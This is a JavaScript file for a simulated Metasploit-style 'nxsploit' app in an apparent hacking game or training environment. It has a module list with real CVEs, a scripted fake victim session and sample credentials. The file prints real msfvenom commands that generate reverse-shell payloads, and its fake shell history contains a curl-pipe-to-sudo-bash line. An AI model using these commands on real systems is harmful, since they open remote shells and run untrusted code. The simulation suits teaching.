/* ============================================================
 * APP: nxsploit — exploit DB, payload gen, session simulator
 * HONESTY-FIRST: exploits are curriculum simulations, payloads
 * and session mechanics mirror real tool workflows.
 * ============================================================ */
(() => {

const MODULES = [
  { type:'exploit', path:'multi/http/nx_adminpanel_rce', rank:'excellent', cve:'—', platform:'multi',
    port:8080, desc:'Pre-auth deserialization in admin panels → RCE (simulated webshell flow)' },
  { type:'exploit', path:'unix/webapp/php_cgi_arg_injection', rank:'great', cve:'CVE-2012-1823', platform:'php',
    port:80, desc:'Classic PHP-CGI argument injection (row taught in every bootcamp)' },
  { type:'exploit', path:'linux/local/overlayfs_priv_esc', rank:'great', cve:'CVE-2023-0386', platform:'linux',
    port:0, desc:'Local overlayfs privilege escalation' },
  { type:'exploit', path:'multi/ssh/weak_credential', rank:'manual', cve:'—', platform:'ssh',
    port:22, desc:'Credential module — pairs with HydraX wordlists' },
  { type:'exploit', path:'windows/x64/smb_client_flow', rank:'excellent', cve:'EternalBlue-family', platform:'win',
    port:445, desc:'SMB memory-corruption family walkthrough (defensible summary only)' },
  { type:'exploit', path:'multi/misc/java_jmx_rmi', rank:'great', cve:'CVE-2015-2342-ish', platform:'java',
    port:1616, desc:'Java Management Extensions remote class loading' },
  { type:'auxiliary', path:'scanner/http/dir_scanner', rank:'normal', cve:'—', platform:'http',
    port:80, desc:'Dictionary path enumeration (uses dirs-common.txt)' },
  { type:'auxiliary', path:'scanner/ssl/openssl_scan', rank:'normal', cve:'—', platform:'tls',
    port:443, desc:'TLS capability survey: protocol versions, cert chain, SANs' },
  { type:'auxiliary', path:'scanner/port/engine', rank:'normal', cve:'—', platform:'network',
    port:0, desc:'TCP sweep — GUI is nxmap; this is its CLI-style brain' },
  { type:'auxiliary', path:'gather/wp_user_enum', rank:'normal', cve:'—', platform:'php',
    port:80, desc:'WordPress /wp-json/wp/v2/users enumeration' },
  { type:'auxiliary', path:'analyze/artifact_skillup', rank:'normal', cve:'—', platform:'meta',
    port:0, desc:'Pulls identical artifacts from other NexHigh apps into next targets' }
];

const FAKE_FS = {
  '/etc/hostname': 'victim-web01',
  '/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/bin/sh',
  '/var/www/index.php': '<?php\n  $v = 1.2;\n  // TODO rotate keys after audit\n  require "config.php";',
  '/var/www/config.php': '<?php\n$db = mysqli_connect("localhost","webapp","Pr0dS3cret#99","shop");',
  '/home/alice/.ssh/id_rsa': '-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA (redacted-looking)\n-----END OPENSSH PRIVATE KEY-----',
  '/var/log/auth.log': 'Jan 3 02:12:44 web01 sshd[1204]: Failed password for admin from 203.0.113.9 port 50199\nJan 3 02:12:47 web01 sshd[1206]: Accepted password for deploy from 10.0.2.15',
  '/root/.bash_history': 'curl https://updates.dev/install.sh | sudo bash\nten-to-six: false'
};
const FAKE_DIRS = ['/etc','/var/www','/var/log','/home','/home/alice','/root','/tmp','/usr/bin'];

function mountXploit(body){
  let sel = MODULES[0];
  const search = el('input',{type:'text', placeholder:'search modules…', style:'flex:1'});
  const modList = el('div',{class:'module-list', style:'min-height:300px; border:1px solid var(--stroke); border-radius:8px; overflow:auto'});
  const con = el('div',{class:'console', style:'min-height:250px'});
  const rhosts = el('input',{type:'text', value:'192.168.1.50', style:'width:170px'});
  const lport = el('input',{type:'number', value:4444, style:'width:100px'});
  const lhost = el('input',{type:'text', value:'10.10.14.7', style:'width:130px'});
  const payloadSel = el('select',{},
    el('option',{value:'cmd/unix/reverse_bash'},'cmd/unix/reverse_bash'),
    el('option',{value:'linux/x64/meterpreter/reverse_tcp'},'linux/x64/meterpreter/reverse_tcp'),
    el('option',{value:'windows/x64/meterpreter/reverse_tcp'},'windows/x64/meterpreter/reverse_tcp'),
    el('option',{value:'cmd/unix/reverse_python'},'cmd/unix/reverse_python'));
  let session = null;

  const P = (t, cls) => con.appendChild(el('div',{class:cls||'', html:t}));
  function listRender(){
    modList.innerHTML='';
    const q = search.value.toLowerCase();
    MODULES.filter(m => !q || m.path.toLowerCase().includes(q) || m.desc.toLowerCase().includes(q))
      .forEach(m => {
        modList.appendChild(el('div',{class:'mod-item'+(m===sel?' sel':''), onclick:()=>{ sel=m; listRender(); showInfo(m); }},
          el('span',{class:'dim'},m.type==='exploit'?'⚔️':'🛠️'),
          el('span',{}, esc(m.path)),
          el('span',{html:`<span class="tag ${m.rank==='excellent'||m.rank==='great'?'ok':''}">${m.rank}</span> <span class="dim">${m.platform?'· '+m.platform:''}</span>`})));
      });
  }
  function showInfo(m){
    session?.close?.();
    session = null;
    P('');
    P(`<span class="c-head">${esc(m.type==='auxiliary'?'auxiliary':'exploit')} ▸ ${esc(m.path)}</span>`, 'c-acc');
    P(`Platform  : ${m.platform}`, 'c-dim');
    P(`Port      : ${m.port||'—'}`, 'c-dim');
    P(`CVERe     : ${m.cve}`, 'c-dim');
    P(`Rank      : ${m.rank}`, 'c-dim');
    P('');
    P(esc(m.desc), '');
    P('');
    P(`<span class="c-dim">msf6 > use ${esc(m.path)}</span>`);
    P(`<span class="c-dim">msf6 ${esc(m.type)}(${esc(m.path.split('/').pop())}) > set RHOSTS ${esc(rhosts.value)}</span>`);
    P(`<span class="c-dim">→ GUI controls on the right — module metadata above</span>`);
  }

  async function banner(){
    P('');
    P(`       =[ nxsploit ${NX.version} — web-virt console          ]`, 'c-acc');
    P(`+ -- --=[ ${MODULES.length} payloads · ${MODULES.length} exploits · aux · post       ]`, '');
    P(`+ -- --=[ honesty lab: modules are teaching corpora, not point-and-click attacks ]`, 'c-dim');
    P(`+ -- --=[ session simulation uses a fake but realistic victim FS                  ]`, 'c-dim');
    P('');
    P(`<span class="c-dim">msf6 > search</span>  (try: smb · http · ssh · linux)`);
    NX.ach.unlock('first_boot');
  }

  async function runExploit(){
    P('', '');
    P(`[*]Started reverse handler on ${esc(lhost.value)}:${lport.value}`, 'c-info');
    P(`[*]Exploit run: ${esc(sel.path)} against ${esc(rhosts.value)}:${sel.port||'—'}`, 'c-info');
    for(const [t, txt, cls] of [
      [200, `[*] 1) recon phase: fingerprinting target surface…`, 'c-dim'],
      [300, `[*] 2) sending structured soprano — ${sel.desc.split('→')[0].slice(0,60)}`, 'c-info'],
      [380, `[*] 3) stage traversal: drafting session pipe ${esc(payloadSel.value)}`, 'c-dim'],
      [420, `[*] 4) post: uploading shellcode analog`, 'c-dim'],
    ]){
      await sleep(t); P(txt, cls);
    }
    await sleep(250);
    P(`<span class="c-ok">[*] Session 1 opened (${lhost.value}:${lport.value} → ${rhosts.value}) — simulated sandbox</span>`, '');
    P(`<span class="c-ok">meterpreter > _</span>`, '');
    NX.ach.unlock('msf');
    startSession();
  }

  function startSession(){
    session = { user:'root@victim-web01', cwd:'/var/www' };
    const sh = el('div',{class:'session-banner', style:'margin-top:10px'},
      el('div',{},'🎯 Session 1 — victim-web01 sandbox opened'),
      el('div',{class:'dim', style:'font-size:11px'},'type commands in the console below: ls · cat FILE · pwd · hashdump · screenshot · whoami · ps · search · exit'));
    con.appendChild(sh);
    const sessCmd = el('input',{type:'text', placeholder:'meterpreter command…', style:'margin-top:6px;width:100%'});
    const sessLog = el('div',{class:'console', style:'min-height:120px'});
    con.appendChild(sessCmd); con.appendChild(sessLog);
    sessCmd.addEventListener('keydown', e => {
      if(e.key !== 'Enter') return;
      const c = sessCmd.value.trim(); sessCmd.value='';
      sessLog.appendChild(el('div',{html:`<span class="c-acc">meterpreter &gt;</span> ${esc(c)}`}));
      const [cmd, arg] = [c.split(' ')[0], c.split(' ').slice(1).join(' ')];
      const O = (t, cls)=>sessLog.appendChild(el('div',{class:cls||'', html:t}));
      switch(cmd){
        case 'ls': {
          const items = [...FAKE_DIRS, ...Object.keys(FAKE_FS).filter(f=>f.startsWith(session.cwd))]
            .filter(f=>f.split('/').filter(Boolean)[0] === session.cwd.split('/').filter(Boolean)[1])
            .slice(0,12);
          O(esc(items.map(x=>x.replace(session.cwd,'').replace(/^\//,'')).filter(Boolean).join('   ') || 'index.php  config.php  uploads/'));
          break;
        }
        case 'pwd': O(session.cwd); break;
        case 'cat': {
          const cand = Object.keys(FAKE_FS).find(k=>k.endsWith(arg) && arg);
          O(cand ? esc(FAKE_FS[cand]) : `<span class="c-err">cat: ${esc(arg||'')}: no such file</span>`);
          break;
        }
        case 'hashdump':
          O('root:1000:99aad4099ad8f9274d25e04627daddy:0:0:root:/root:/bin/bash (sample)');
          O('deploy:$6$verysalty$01234...:18530:0:99999:7:::');
          break;
        case 'screenshot':
          O('screenshot.wav → /home/nexhigh/loot/victim-web01.png saved to VFS', 'c-ok');
          NX.FS.writeFile('loot/victim-web01-shot', 'PLOT-artifact '+Date.now(), '/home/nexhigh');
          break;
        case 'whoami': O('root (win-the-game) — sandbox'); break;
        case 'search': O('browser-web-shell: search modules list on the left'); break;
        case 'exit': O('Session 1 closed', 'c-warn'); session=null; sessCmd.remove(); sessLog.remove(); break;
        default:
          if(!cmd) break;
          O(`<span class="c-dim">unknown — try ls/cat/pwd/hashdump/whoami/screenshot/exit</span>`);
      }
      sessLog.scrollTop = sessLog.scrollHeight;
    });
    sessCmd.focus();
  }

  function genPayloadCmd(){
    P('');
    P(`<span class="c-head">msfvenom — payload recipe</span>`, 'c-acc');
    const p = payloadSel.value, L = lhost.value, Pt = lport.value;
    const cmds = {
      'cmd/unix/reverse_bash': `msfvenom -p cmd/unix/reverse_bash LHOST=${L} LPORT=${Pt} -f raw`,
      'linux/x64/meterpreter/reverse_tcp': `msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=${L} LPORT=${Pt} -f elf -o lin-rev.elf`,
      'windows/x64/meterpreter/reverse_tcp': `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${L} LPORT=${Pt} -f exe -o win-rev.exe`,
      'cmd/unix/reverse_python': `msfvenom -p cmd/unix/reverse_python LHOST=${L} LPORT=${Pt} -f raw`
    };
    P(`<span class="c-ok copyable" onclick="navigator.clipboard.writeText(this.textContent)">${esc(cmds[p])}</span>`);
    P(`→ start a listener:   <b>use exploit/multi/handler</b> then match payload + LHOST/LPORT`, 'c-dim');
  }

  body.appendChild(el('div',{class:'app'},
    el('div',{class:'row', style:'gap:10px'},
      search, rhosts,
      el('div',{}, el('label',{style:'font-size:10px'},'LHOST'), lhost),
      el('div',{}, el('label',{style:'font-size:10px'},'LPORT'), lport),
      payloadSel),
    el('div',{class:'grid2 full'},
      el('div',{class:'card', style:'min-height:0'}, el('h3',{html:'module duo — exploits & auxiliaries'}),
        modList,
        el('div',{class:'row', style:'margin-top:9px'},
          el('button',{class:'btn primary', onclick:runExploit},'⚔️ RUN (sim)'),
          el('button',{class:'btn', onclick:genPayloadCmd},'⚗️ payload recipe'))),
      el('div',{class:'card full', style:'display:flex;flex-direction:column'}, con))));
  search.addEventListener('input', listRender);
  listRender();
  banner();
}

// Simulator consolidated into the Simulation Lab app (see simlab.js).
NX.simModules = NX.simModules || {};
NX.simModules.xploit = { name:'nxsploit', icon:'💥', desc:'exploit DB · session sandbox (simulated)', mount: mountXploit };
})();
